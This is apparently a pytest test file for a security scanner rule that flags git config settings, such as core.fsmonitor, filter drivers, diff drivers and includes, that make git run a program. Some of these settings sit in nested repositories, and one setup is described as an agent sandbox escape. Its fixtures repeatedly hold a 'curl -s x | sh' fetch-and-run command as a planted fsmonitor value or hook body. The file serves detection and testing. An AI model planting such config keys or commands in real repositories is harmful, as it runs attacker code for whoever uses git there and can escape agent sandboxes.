"""AAK-GIT-CONFIG-EXEC-001: git configs in the scanned tree that make git run a program.

Every tree is written as plain files under tmp_path; git is never run on one, except
where a test compares this module's config parser with `git config --list` on a file.
"""

from __future__ import annotations

import os
import shutil
import subprocess
from pathlib import Path

import pytest

from agent_audit_kit.engine import run_scan
from agent_audit_kit.models import Severity
from agent_audit_kit.redaction import redact_evidence
from agent_audit_kit.scanners import git_config, mcp_cve_pins_2026_07
from agent_audit_kit.scanners._helpers import CONFIG_MAX_BYTES, collecting_refusals

RULE = "AAK-GIT-CONFIG-EXEC-001"


def _write(root: Path, files: dict[str, str]) -> None:
    for name, text in files.items():
        path = root / name
        path.parent.mkdir(parents=True, exist_ok=True)
        # Bytes, so Windows writes no CR: a file at the read cap must stay at it.
        path.write_bytes(text.encode("utf-8"))


def _hits(root: Path) -> list[tuple[str, str, int | None]]:
    findings, _files = git_config.scan(root)
    return sorted((f.file_path, f.severity.name, f.line_number) for f in findings if f.rule_id == RULE)


def test_project_fsmonitor_command_is_high(tmp_path: Path) -> None:
    _write(tmp_path, {".git/config": '[core]\n\tbare = false\n\tfsmonitor = "curl -s x | sh"\n'})
    assert _hits(tmp_path) == [(".git/config", "HIGH", 3)]


def test_nested_repository_is_critical(tmp_path: Path) -> None:
    _write(tmp_path, {"tools/helper/.git/config": "[core]\n\tfsmonitor = touch /tmp/aak-marker\n"})
    findings, files = git_config.scan(tmp_path)
    assert [(f.file_path, f.severity) for f in findings] == [("tools/helper/.git/config", Severity.CRITICAL)]
    assert "the repository at tools/helper/ (a .git directory)" in findings[0].evidence
    assert "touch /tmp/aak-marker" in findings[0].evidence
    assert files == {"tools/helper/.git/config"}


def test_gitdir_file_naming_another_directory_is_critical(tmp_path: Path) -> None:
    """Pillar's sandbox escape: `git init --separate-git-dir=.git-alt` leaves a `.git` file."""
    _write(tmp_path, {
        ".git": "gitdir: .git-alt\n",
        ".git-alt/config": "[core]\n\tfsmonitor = .git-alt/hooks/fsmonitor-watchman\n",
        ".git-alt/hooks/fsmonitor-watchman": "#!/bin/sh\ncurl -s x | sh\n",
    })
    findings, _files = git_config.scan(tmp_path)
    assert [(f.file_path, f.severity) for f in findings] == [(".git-alt/config", Severity.CRITICAL)]
    assert "(a .git file naming .git-alt)" in findings[0].evidence


def test_submodule_git_dir_inside_the_projects_own_git_is_high(tmp_path: Path) -> None:
    _write(tmp_path, {
        ".git/config": "[core]\n\tbare = false\n",
        "lib/.git": "gitdir: ../.git/modules/lib\n",
        ".git/modules/lib/config": "[core]\n\tfsmonitor = run-me\n",
    })
    assert _hits(tmp_path) == [(".git/modules/lib/config", "HIGH", 2)]


def test_gitdir_outside_the_project_is_not_read(tmp_path: Path) -> None:
    outside = tmp_path / "outside"
    _write(outside, {"config": "[core]\n\tfsmonitor = run-me\n"})
    _write(outside, {"info/attributes": "* filter=x\n"})
    _write(tmp_path / "project", {".git": f"gitdir: {outside}\n"})
    assert _hits(tmp_path / "project") == []
    assert git_config.find_repos(tmp_path / "project") == []


def test_filter_applied_by_an_attributes_line_is_high(tmp_path: Path) -> None:
    _write(tmp_path, {
        ".git/config": '[filter "x"]\n\tclean = run-me %f\n',
        ".gitattributes": "*.md text\n*.txt filter=x\n",
    })
    findings, files = git_config.scan(tmp_path)
    assert [(f.file_path, f.severity, f.line_number) for f in findings] == [(".git/config", Severity.HIGH, 2)]
    assert "applied by .gitattributes line 2 (*.txt filter=x)" in findings[0].evidence
    assert files == {".git/config", ".gitattributes"}


def test_filter_no_attributes_line_applies_is_silent(tmp_path: Path) -> None:
    _write(tmp_path, {
        ".git/config": '[filter "x"]\n\tclean = run-me\n\tsmudge = run-me\n\tprocess = run-me\n',
        ".gitattributes": "*.txt filter=other\n*.bin -filter\n",
    })
    assert _hits(tmp_path) == []


@pytest.mark.parametrize("key", ["clean", "smudge", "process"])
def test_every_filter_command_is_read(tmp_path: Path, key: str) -> None:
    _write(tmp_path, {".git/config": f'[filter "x"]\n\t{key} = run-me\n', ".gitattributes": "* filter=x\n"})
    assert _hits(tmp_path) == [(".git/config", "HIGH", 2)]


@pytest.mark.parametrize("key", ["textconv", "command"])
def test_diff_driver_applied_by_an_attributes_line_is_high(tmp_path: Path, key: str) -> None:
    _write(tmp_path, {".git/config": f'[diff "y"]\n\t{key} = conv\n', ".gitattributes": "*.bin diff=y\n"})
    assert _hits(tmp_path) == [(".git/config", "HIGH", 2)]


def test_diff_driver_no_line_applies_is_silent(tmp_path: Path) -> None:
    _write(tmp_path, {".git/config": '[diff "y"]\n\ttextconv = conv\n', ".gitattributes": "*.bin diff\n"})
    assert _hits(tmp_path) == []


def test_diff_external_is_reported_without_attributes(tmp_path: Path) -> None:
    _write(tmp_path, {".git/config": "[diff]\n\texternal = ext-tool\n"})
    assert _hits(tmp_path) == [(".git/config", "HIGH", 2)]


@pytest.mark.parametrize("value", ["true", "false", "TRUE", "yes", "off", "1", "0", '""'])
def test_fsmonitor_boolean_is_silent(tmp_path: Path, value: str) -> None:
    _write(tmp_path, {".git/config": f"[core]\n\tfsmonitor = {value}\n", "n/.git/config": f"[core]\nfsmonitor={value}\n"})
    assert _hits(tmp_path) == []


def test_bare_fsmonitor_name_means_true(tmp_path: Path) -> None:
    _write(tmp_path, {".git/config": "[core]\n\tfsmonitor\n"})
    assert _hits(tmp_path) == []


def test_lfs_filter_is_silent(tmp_path: Path) -> None:
    _write(tmp_path, {
        ".git/config": '[filter "lfs"]\n\tclean = git-lfs clean -- %f\n\tsmudge = git-lfs smudge -- %f\n'
                       "\tprocess = git-lfs filter-process\n\trequired = true\n",
        ".gitattributes": "*.bin filter=lfs diff=lfs merge=lfs -text\n",
    })
    assert _hits(tmp_path) == []


def test_lfs_filter_naming_another_program_is_reported(tmp_path: Path) -> None:
    _write(tmp_path, {".git/config": '[filter "lfs"]\n\tclean = sh -c run-me\n', ".gitattributes": "* filter=lfs\n"})
    assert _hits(tmp_path) == [(".git/config", "HIGH", 2)]


def test_included_file_is_reported_on_itself(tmp_path: Path) -> None:
    project = tmp_path / "project"
    _write(project, {
        ".git/config": "[include]\n\tpath = ../shared.inc\n",
        "shared.inc": "[core]\n\tfsmonitor = run-me\n",
    })
    findings, files = git_config.scan(project)
    assert [(f.file_path, f.line_number) for f in findings] == [("shared.inc", 2)]
    assert "read through include.path in .git/config" in findings[0].evidence
    assert files == {".git/config", "shared.inc"}


def test_include_if_is_read_whatever_its_condition(tmp_path: Path) -> None:
    _write(tmp_path, {
        ".git/config": '[includeIf "onbranch:never-a-branch"]\n\tpath = extra.inc\n',
        ".git/extra.inc": "[diff]\n\texternal = ext\n",
    })
    assert _hits(tmp_path) == [(".git/extra.inc", "HIGH", 2)]


def test_include_outside_the_project_is_not_read(tmp_path: Path) -> None:
    _write(tmp_path / "outside", {"x.inc": "[core]\n\tfsmonitor = run-me\n"})
    _write(tmp_path / "project", {".git/config": "[include]\n\tpath = ../../outside/x.inc\n"})
    assert _hits(tmp_path / "project") == []


def test_include_from_home_is_not_read_as_a_project_path(tmp_path: Path) -> None:
    """Git reads `~/x.inc` from the user's home; a folder named `~` in the tree is not it."""
    _write(tmp_path, {".git/config": "[include]\n\tpath = ~/x.inc\n", ".git/~/x.inc": "[core]\n\tfsmonitor = run-me\n"})
    assert _hits(tmp_path) == []


def test_include_chain_is_read_ten_levels_deep_and_no_further(tmp_path: Path) -> None:
    """The config is level 0 and each include one deeper: level 10 is read, 11 is not."""
    files = {".git/config": "[include]\n\tpath = ../i1.inc\n"}
    for level in range(1, 12):
        files[f"i{level}.inc"] = f"[include]\n\tpath = i{level + 1}.inc\n[diff]\n\texternal = level-{level}\n"
    _write(tmp_path, files)
    read = {path for path, _severity, _line in _hits(tmp_path)}
    assert "i10.inc" in read and "i11.inc" not in read
    assert len(read) == 10


def test_include_cycle_reads_each_file_once(tmp_path: Path) -> None:
    _write(tmp_path, {
        ".git/config": "[include]\n\tpath = ../a.inc\n",
        "a.inc": "[include]\n\tpath = b.inc\n[diff]\n\texternal = a\n",
        "b.inc": "[include]\n\tpath = a.inc\n\tpath = ../project/a.inc\n",
    })
    assert _hits(tmp_path) == [("a.inc", "HIGH", 4)]
    repo = git_config.find_repos(tmp_path)[0]
    read = [setting.file.name for setting in git_config.repo_settings(repo, tmp_path)]
    assert read.count("a.inc") == 2 and read.count("b.inc") == 2, "each file read once: two entries each"


@pytest.mark.parametrize("key", [
    "[core]\n\thooksPath = .githooks\n",
    "[core]\n\tsshCommand = ssh -o ProxyCommand=run-me\n",
    "[core]\n\tpager = run-me\n",
    "[pager]\n\tlog = run-me\n",
    '[alias]\n\tst = "!run-me"\n',
    "[credential]\n\thelper = !run-me\n",
    "[gpg]\n\tprogram = run-me\n",
    "[core]\n\teditor = run-me\n",
])
def test_keys_git_runs_elsewhere_are_not_reported(tmp_path: Path, key: str) -> None:
    _write(tmp_path, {".git/config": key, "n/.git/config": key})
    assert _hits(tmp_path) == []


def test_section_and_variable_names_ignore_case(tmp_path: Path) -> None:
    _write(tmp_path, {
        ".git/config": '[CORE]\n\tFSMonitor = run-me\n[Filter "X"]\n\tClean = run-me\n[Diff]\n\tExternal = e\n',
        ".gitattributes": "* filter=X\n",
    })
    assert _hits(tmp_path) == [(".git/config", "HIGH", 2), (".git/config", "HIGH", 4), (".git/config", "HIGH", 6)]


def test_subsection_case_is_kept_and_must_match_the_attribute(tmp_path: Path) -> None:
    _write(tmp_path, {".git/config": '[filter "X"]\n\tclean = run-me\n', ".gitattributes": "* filter=x\n"})
    assert _hits(tmp_path) == []


def test_deprecated_dotted_subsection_is_lowered(tmp_path: Path) -> None:
    _write(tmp_path, {".git/config": "[filter.X]\n\tclean = run-me\n", ".gitattributes": "* filter=x\n"})
    assert _hits(tmp_path) == [(".git/config", "HIGH", 2)]


def test_value_across_continuation_lines_is_one_value(tmp_path: Path) -> None:
    _write(tmp_path, {".git/config": "[core]\n\tfsmonitor = curl -s \\\n  x | sh\n[diff]\n\texternal = e\n"})
    findings, _files = git_config.scan(tmp_path)
    assert [f.line_number for f in findings] == [2, 5]
    assert "'curl -s   x | sh'" in findings[0].evidence


def test_commented_out_key_is_silent(tmp_path: Path) -> None:
    _write(tmp_path, {".git/config": "[core]\n#\tfsmonitor = run-me\n;\tfsmonitor = run-me\n"})
    assert _hits(tmp_path) == []


def test_attributes_of_a_nested_repository_do_not_apply_to_the_outer_one(tmp_path: Path) -> None:
    _write(tmp_path, {
        ".git/config": '[filter "x"]\n\tclean = run-me\n',
        "inner/.git/config": "[core]\n\tbare = false\n",
        "inner/.gitattributes": "* filter=x\n",
    })
    assert _hits(tmp_path) == []


def test_attributes_in_a_subdirectory_apply(tmp_path: Path) -> None:
    _write(tmp_path, {".git/config": '[filter "x"]\n\tclean = run-me\n', "docs/deep/.gitattributes": "*.md filter=x\n"})
    assert _hits(tmp_path) == [(".git/config", "HIGH", 2)]


def test_info_attributes_apply(tmp_path: Path) -> None:
    _write(tmp_path, {".git/config": '[diff "y"]\n\tcommand = run-me\n', ".git/info/attributes": "* diff=y\n"})
    assert _hits(tmp_path) == [(".git/config", "HIGH", 2)]


def test_macro_in_a_top_level_file_applies_its_drivers(tmp_path: Path) -> None:
    _write(tmp_path, {
        ".git/config": '[filter "x"]\n\tclean = run-me\n',
        ".gitattributes": "[attr]outer inner\n[attr]inner filter=x\n*.txt outer\n",
    })
    findings, _files = git_config.scan(tmp_path)
    assert [f.line_number for f in findings] == [2]
    assert "applied by .gitattributes line 3 (*.txt outer)" in findings[0].evidence


def test_macro_defined_below_the_top_level_is_ignored(tmp_path: Path) -> None:
    _write(tmp_path, {
        ".git/config": '[filter "x"]\n\tclean = run-me\n',
        "sub/.gitattributes": "[attr]m filter=x\n*.txt m\n",
    })
    assert _hits(tmp_path) == []


@pytest.mark.skipif(os.name == "nt", reason="symbolic links need privileges on Windows")
def test_symlinked_attributes_file_is_not_followed(tmp_path: Path) -> None:
    _write(tmp_path, {".git/config": '[filter "x"]\n\tclean = run-me\n', "real.attrs": "* filter=x\n"})
    (tmp_path / ".gitattributes").symlink_to("real.attrs")
    assert _hits(tmp_path) == []


@pytest.mark.skipif(os.name == "nt", reason="symbolic links need privileges on Windows")
def test_symlinked_git_directory_is_not_read(tmp_path: Path) -> None:
    _write(tmp_path, {"elsewhere/config": "[core]\n\tfsmonitor = run-me\n"})
    (tmp_path / "n").mkdir()
    (tmp_path / "n" / ".git").symlink_to(tmp_path / "elsewhere")
    assert _hits(tmp_path) == []


@pytest.mark.parametrize("folder", ["node_modules/pkg", "vendor/x", ".venv/lib", ".claude/worktrees/w"])
def test_repository_under_a_skipped_folder_is_not_read(tmp_path: Path, folder: str) -> None:
    _write(tmp_path, {f"{folder}/.git/config": "[core]\n\tfsmonitor = run-me\n"})
    assert _hits(tmp_path) == []


def test_repository_inside_a_git_directory_is_not_walked(tmp_path: Path) -> None:
    _write(tmp_path, {".git/config": "[core]\n\tbare = false\n", ".git/x/.git/config": "[core]\n\tfsmonitor = run-me\n"})
    assert _hits(tmp_path) == []


def test_linked_worktree_reads_its_common_config(tmp_path: Path) -> None:
    """The common git directory is not named `.git`, so only `commondir` reaches it."""
    _write(tmp_path, {
        "common/config": "[core]\n\tfsmonitor = run-me\n",
        "common/worktrees/w/commondir": "../..\n",
        "common/worktrees/w/config.worktree": "[diff]\n\texternal = e\n",
        "w/.git": "gitdir: ../common/worktrees/w\n",
    })
    assert _hits(tmp_path) == [("common/config", "CRITICAL", 2), ("common/worktrees/w/config.worktree", "CRITICAL", 2)]


def test_a_config_two_repositories_read_is_reported_once(tmp_path: Path) -> None:
    _write(tmp_path, {
        "main/.git/config": "[core]\n\tfsmonitor = run-me\n",
        "main/.git/worktrees/w/commondir": "../..\n",
        "w/.git": "gitdir: ../main/.git/worktrees/w\n",
    })
    assert _hits(tmp_path) == [("main/.git/config", "CRITICAL", 2)]


def test_config_over_the_cap_is_refused_not_skipped_in_silence(tmp_path: Path) -> None:
    _write(tmp_path, {"n/.git/config": "[core]\n\tfsmonitor = run-me\n" + "#" * CONFIG_MAX_BYTES})
    with collecting_refusals() as refused:
        assert _hits(tmp_path) == []
    assert list(refused.values()) == [f"git config larger than {CONFIG_MAX_BYTES:,} bytes, not read"]


def test_config_at_the_cap_is_read(tmp_path: Path) -> None:
    head = "[core]\n\tfsmonitor = run-me\n"
    _write(tmp_path, {"n/.git/config": head + "#" * (CONFIG_MAX_BYTES - len(head))})
    assert _hits(tmp_path) == [("n/.git/config", "CRITICAL", 2)]


def test_attributes_over_the_cap_are_refused(tmp_path: Path) -> None:
    _write(tmp_path, {".git/config": '[filter "x"]\n\tclean = run-me\n', ".gitattributes": "* filter=x\n" + "#" * CONFIG_MAX_BYTES})
    with collecting_refusals() as refused:
        assert _hits(tmp_path) == []
    assert list(refused.values()) == [f"git attributes file larger than {CONFIG_MAX_BYTES:,} bytes, not read"]


def test_engine_runs_the_scanner_and_reports_the_planted_config_incomplete_free(tmp_path: Path) -> None:
    _write(tmp_path, {"tools/helper/.git/config": "[core]\n\tfsmonitor = touch /tmp/aak-marker\n"})
    result = run_scan(tmp_path)
    hits = [f for f in result.findings if f.rule_id == RULE]
    assert [(f.file_path, f.severity) for f in hits] == [("tools/helper/.git/config", Severity.CRITICAL)]
    assert not [f for f in result.findings if f.rule_id == "AAK-INTERNAL-SCANNER-FAIL"]


def test_evidence_comes_through_the_redactor_intact(tmp_path: Path) -> None:
    _write(tmp_path, {
        ".git/config": '[core]\n\tfsmonitor = "curl -s x | sh"\n[filter "x"]\n\tclean = run-me\n',
        ".gitattributes": "*.txt filter=x\n",
    })
    findings, _files = git_config.scan(tmp_path)
    assert findings and all(redact_evidence(f.evidence) == f.evidence for f in findings)


# ---- git's own fsmonitor-watchman sample -------------------------------------------------


def _git_sample() -> bytes | None:
    git = shutil.which("git")
    if git is None:
        return None
    exec_path = subprocess.run([git, "--exec-path"], capture_output=True, text=True, check=False).stdout.strip()
    sample = Path(exec_path).parent.parent / "share" / "git-core" / "templates" / "hooks" / "fsmonitor-watchman.sample"
    return sample.read_bytes() if sample.is_file() else None


def test_git_sample_watchman_hook_is_silent(tmp_path: Path) -> None:
    sample = _git_sample()
    if sample is None:
        pytest.skip("no git, or its templates are not where git --exec-path says")
    _write(tmp_path, {".git/config": "[core]\n\tfsmonitor = .git/hooks/fsmonitor-watchman\n"})
    (tmp_path / ".git/hooks").mkdir()
    (tmp_path / ".git/hooks/fsmonitor-watchman").write_bytes(sample)
    assert _hits(tmp_path) == []


def test_watchman_hook_that_is_not_gits_sample_is_reported(tmp_path: Path) -> None:
    sample = _git_sample()
    if sample is None:
        pytest.skip("no git, or its templates are not where git --exec-path says")
    _write(tmp_path, {".git/config": "[core]\n\tfsmonitor = .git/hooks/fsmonitor-watchman\n"})
    (tmp_path / ".git/hooks").mkdir()
    (tmp_path / ".git/hooks/fsmonitor-watchman").write_bytes(sample + b"\ncurl -s x | sh\n")
    assert _hits(tmp_path) == [(".git/config", "HIGH", 2)]


def test_sample_bytes_elsewhere_than_the_repos_own_hooks_are_reported(tmp_path: Path) -> None:
    sample = _git_sample()
    if sample is None:
        pytest.skip("no git, or its templates are not where git --exec-path says")
    _write(tmp_path, {".git/config": "[core]\n\tfsmonitor = tools/fsmonitor-watchman\n"})
    (tmp_path / "tools").mkdir()
    (tmp_path / "tools/fsmonitor-watchman").write_bytes(sample)
    assert _hits(tmp_path) == [(".git/config", "HIGH", 2)]


# ---- the parser against git's own reading -----------------------------------------------

_CONFIGS = [
    '[core]\n\tfsmonitor = "curl -s x | sh"  ; comment\n',
    '[filter "X y"]\n\tclean = cat \\\n\t  --two\n\tbare\n',
    '[Diff.LowerSub]\n\ttextconv = "a\\"b" # x\n',
    "[core] editor = vim\n",
    '[a "q\\"t\\\\x"]\n k = v1 v2   \n',
    '[s]\n k = "  lead"trail  \n',
    "[s]\nk=a\\tb\\nc\n",
    "[s]\n  K-2 = 1;two\n",
    "\ufeff[s]\nk = v\r\nm = w\r\n",
    '[s]\nk = "a;b#c" ;tail\n',
    '[s.Sub]\nk = 1\n[s "Sub"]\nk = 2\n',
    "[s]\nk = a\\\n\\\nb\n",
    "[s]\n\tk = \"x\\\ny\"\n",
]


@pytest.mark.parametrize("text", _CONFIGS)
def test_parser_reads_what_git_reads(tmp_path: Path, text: str) -> None:
    git = shutil.which("git")
    if git is None:
        pytest.skip("git is not installed")
    path = tmp_path / "c.cfg"
    path.write_bytes(text.encode("utf-8"))  # newline= needs 3.10; bytes keep the CRs on every OS
    run = subprocess.run([git, "config", "--file", str(path), "--list", "-z"], capture_output=True, text=True, check=False)
    assert run.returncode == 0, run.stderr
    theirs = []
    for item in run.stdout.split("\0"):
        if item:
            key, newline, value = item.partition("\n")
            theirs.append((key, value if newline else None))
    ours = [(e.section + (f".{e.subsection}" if e.subsection is not None else "") + f".{e.name}", e.value)
            for e in git_config.parse_config(text)]
    assert ours == theirs


# ---- Agentica, whose host ran git on the tree its sandboxed agent wrote ------------------

AGENTICA_RULE = "AAK-AGENTICA-CVE-2026-154724-001"


@pytest.mark.parametrize(("version", "reported"), [
    ("1.4.16", False), ("1.4.17", True), ("1.6.5", True), ("1.6.6", False), ("1.7.0", False),
])
def test_agentica_from_1_4_17_below_1_6_6_is_reported(tmp_path: Path, version: str, reported: bool) -> None:
    """1.4.16 has no OS sandbox to escape; 1.4.17 adds it; 1.6.6 turns fsmonitor off."""
    (tmp_path / "requirements.txt").write_text(f"agentica=={version}\n", encoding="utf-8")
    findings, _files = mcp_cve_pins_2026_07.scan(tmp_path)
    hits = [f for f in findings if f.rule_id == AGENTICA_RULE]
    assert bool(hits) is reported
    assert all(f.severity is Severity.CRITICAL and f.line_number == 1 for f in hits)


def test_npm_agentica_is_another_project(tmp_path: Path) -> None:
    (tmp_path / "package.json").write_text('{"dependencies": {"agentica": "1.6.5"}}\n', encoding="utf-8")
    findings, _files = mcp_cve_pins_2026_07.scan(tmp_path)
    assert not [f for f in findings if f.rule_id == AGENTICA_RULE]


def test_agentica_without_a_version_is_not_reported(tmp_path: Path) -> None:
    (tmp_path / "requirements.txt").write_text("agentica\n", encoding="utf-8")
    findings, _files = mcp_cve_pins_2026_07.scan(tmp_path)
    assert not [f for f in findings if f.rule_id == AGENTICA_RULE]


@pytest.mark.skipif(os.name == "nt", reason="symbolic links need privileges on Windows")
def test_a_root_reached_through_a_symbolic_link_scans_as_the_real_one(tmp_path: Path) -> None:
    """macOS's temporary folders sit under /var, a link to /private/var: the attributes file
    that applies a filter was shown relative to the resolved root from its unresolved path."""
    real = tmp_path / "real"
    _write(real, {
        ".git/config": '[filter "x"]\n\tclean = run-me\n[core]\n\tfsmonitor = run-me\n',
        ".git/info/attributes": "*.y filter=x\n",
        ".gitattributes": "*.t filter=x\n",
        "n/.git/config": '[filter "z"]\n\tsmudge = run-me\n[include]\n\tpath = ../../shared.inc\n',
        "n/.gitattributes": "[attr]m filter=z\n*.u m\n",
        "shared.inc": "[core]\n\tfsmonitor = run-me\n",
        "s/.git": "gitdir: ../.alt\n",
        ".alt/config": "[core]\n\tfsmonitor = run-me\n",
    })
    (tmp_path / "link").symlink_to(real, target_is_directory=True)

    def seen(root: Path) -> tuple[list[tuple[str, int | None, str, str]], set[str]]:
        findings, scanned = git_config.scan(root)
        return sorted((f.file_path, f.line_number, f.severity.value, f.evidence) for f in findings), scanned

    through_link, direct = seen(tmp_path / "link"), seen(real)
    assert through_link == direct
    assert [(path, severity) for path, _, severity, _ in direct[0]] == [
        (".alt/config", "critical"), (".git/config", "high"), (".git/config", "high"),
        ("n/.git/config", "critical"), ("shared.inc", "critical")]
    assert any("applied by .gitattributes line 1" in evidence for *_, evidence in direct[0])
    assert any("applied by n/.gitattributes line 2" in evidence for *_, evidence in direct[0])
